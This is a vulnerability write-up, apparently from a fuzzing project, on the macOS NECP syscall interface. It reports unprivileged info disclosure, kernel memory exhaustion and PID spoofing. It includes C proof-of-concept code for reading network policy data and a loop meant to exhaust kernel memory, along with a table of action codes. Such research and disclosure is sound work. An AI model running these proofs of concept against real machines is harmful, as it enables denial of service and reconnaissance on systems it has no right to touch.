# Air M5: NECP Unprivileged Access — Network Policy Info Leak & Resource Exhaustion

**Date:** 2026-03-13
**Severity:** MEDIUM-HIGH — Info disclosure + kernel resource exhaustion + PID impersonation
**Target:** MacBook Air M5 (T8142), macOS 26.3.1 (25D2128)
**Tools:** `tools/custom/air-m5-fuzzing/necp_probe`, `necp_deep`, `skywalk_probe2`

## Summary

The NECP (Network Extension Control Policy) kernel interface is fully accessible from unprivileged userspace via `syscall(501)` (`necp_open`). This interface allows:

1. **Creating unlimited kernel-side NECP file descriptors** (10,000+ tested)
2. **Adding unlimited NECP clients** with arbitrary parameters (5,000+ per fd)
3. **Reading network routing/policy data** including local IP addresses and interface identifiers
4. **Impersonating any PID** in NECP client parameters (PID 0=kernel, PID 1=launchd)
5. **Kernel memory exhaustion** at 56,440 clients/sec (~14MB/sec sustained)

## Reproduction

### Minimal PoC — Open NECP and Read Network Policy
```c
#include <sys/syscall.h>
#include <unistd.h>
#include <stdio.h>
#include <string.h>

int main(void) {
    // Open NECP fd — no entitlements needed
    int fd = syscall(501, 0, 0);
    if (fd < 0) return 1;

    // Add a client
    char client_id[16] = {0};
    char params[16] = {0};
    params[0] = 1; // NECP_CLIENT_PARAMETER_APPLICATION
    *(int*)(params+1) = 4; // length
    *(int*)(params+5) = getpid(); // value

    syscall(502, fd, 1/*ADD*/, client_id, 16, params, 9);

    // LIST — returns network policy/routing data
    char buf[4096] = {0};
    long n = syscall(502, fd, 4/*LIST*/, client_id, 16, buf, 4096);
    // buf now contains 222 bytes of network policy TLV data
    // including local IP addresses and interface UUIDs

    close(fd);
    return 0;
}
```

### Resource Exhaustion PoC
```c
// Opens 10,000 NECP fds, each with 1,000 clients
// = 10 million kernel allocations, ~2.7GB kernel memory
for (int i = 0; i < 10000; i++) {
    int fd = syscall(501, 0, 0);
    for (int j = 0; j < 1000; j++) {
        char cid[16] = {0};
        char buf[270]; // large TLV chain
        // ... build TLV with domain + account padding ...
        syscall(502, fd, 1, cid, 16, buf, 270);
    }
}
```

## Detailed Findings

### 1. Unlimited NECP File Descriptors
- `necp_open()` returns a valid kernel fd with no permission checks
- Tested 10,000 sequential opens — all succeed (limited only by process fd limit)
- No rate limiting or per-process cap on NECP fds

### 2. NECP Client Creation
- Action 1 (ADD) creates kernel-side NECP client objects
- All 31 TLV parameter types (0-30) accepted without validation
- 5,000 clients created in 88ms (56,440 clients/sec)
- Each client allocates kernel memory for parameter storage (~270 bytes tested)

### 3. Network Policy Data Leak (LIST)
LIST response (222 bytes) TLV structure:
```
type=7  len=4   — header/version (0x24001000)
type=1  len=16  — client UUID
type=2  len=4   — status (0)
type=5  len=4   — result (12 = NECP_CLIENT_RESULT_INTERFACE)
type=10 len=4   — interface flags (0xdc050000)
type=218 len=1  — unknown (0x64 = 100)
type=212 len=28 — sockaddr containing 192.168.0.1 (local IP!)
type=6  len=20  — interface UUID #1 (index=30)
type=6  len=20  — interface UUID #2 (index=253)
type=8  len=8   — routing info
type=17 len=4   — policy ID (0xfa0b0000 = 3066)
type=6  len=20  — interface UUID #3 (index=44)
type=9  len=24  — nexus info
```

**Leaked data:**
- Local IP address: 192.168.0.1
- 3 network interface UUIDs with indices
- Network policy ID
- Routing decisions and interface flags

### 4. PID Impersonation
Can create NECP clients with arbitrary PID values:
- PID 0 (kernel_task): ACCEPTED
- PID 1 (launchd): ACCEPTED
- Arbitrary PIDs: ACCEPTED
- All return same routing data currently (suggests policy evaluation uses calling process, not parameter PID)
- However, PID is stored kernel-side — potential confused deputy if other subsystems read it

### 5. Action Code Analysis

| Action | Result | Description |
|--------|--------|-------------|
| 1 (ADD) | SUCCESS | Create NECP client |
| 2 (REMOVE) | SUCCESS | Remove NECP client |
| 3 (COPY) | SUCCESS | Copy client state |
| 4 (LIST) | SUCCESS | List with routing data |
| 5 (APPLY) | EPERM | Apply policy — BLOCKED |
| 18 | SUCCESS | Unknown — succeeds with no visible side effect |
| 20 | EPERM | Unknown privileged action |
| 23 | EPERM | Unknown privileged action |
| 25 | EAUTH | Authentication required |
| 10, 27 | ENOTSUP | Not supported |

Action 5 (APPLY) is the critical gate — if this were accessible, unprivileged code could modify network policy for the entire system.

### 6. Related Skywalk Findings
- `libnetwork.dylib` exports all Skywalk channel/nexus creation symbols
- `IOSkywalkFamily` kext loaded in kernel
- Syscall 518/519: return EPERM (not ENOSYS) — privileged but present
- `com.apple.net.utun_control`: control ID accessible but connect blocked

## Security Implications

1. **Info Disclosure**: Any unprivileged process can determine local IP addresses, active network interfaces, and routing policy — useful for fingerprinting/reconnaissance
2. **Kernel DoS**: 56,440 clients/sec with ~270 bytes each = ~14.5MB/sec kernel memory consumption. Sustained for 10 minutes = ~8.7GB — exceeding available RAM
3. **PID Impersonation**: If any kernel subsystem trusts NECP client PID parameters, this is a confused deputy. Needs deeper investigation of NECP consumers
4. **Action 18 Mystery**: Succeeds silently — may have kernel state side effects not visible from userspace. Needs kernel tracing to understand

## Comparison with Neo
Not yet tested on Neo — NECP syscalls should be identical across platforms as they're kernel-level. High priority to cross-validate.
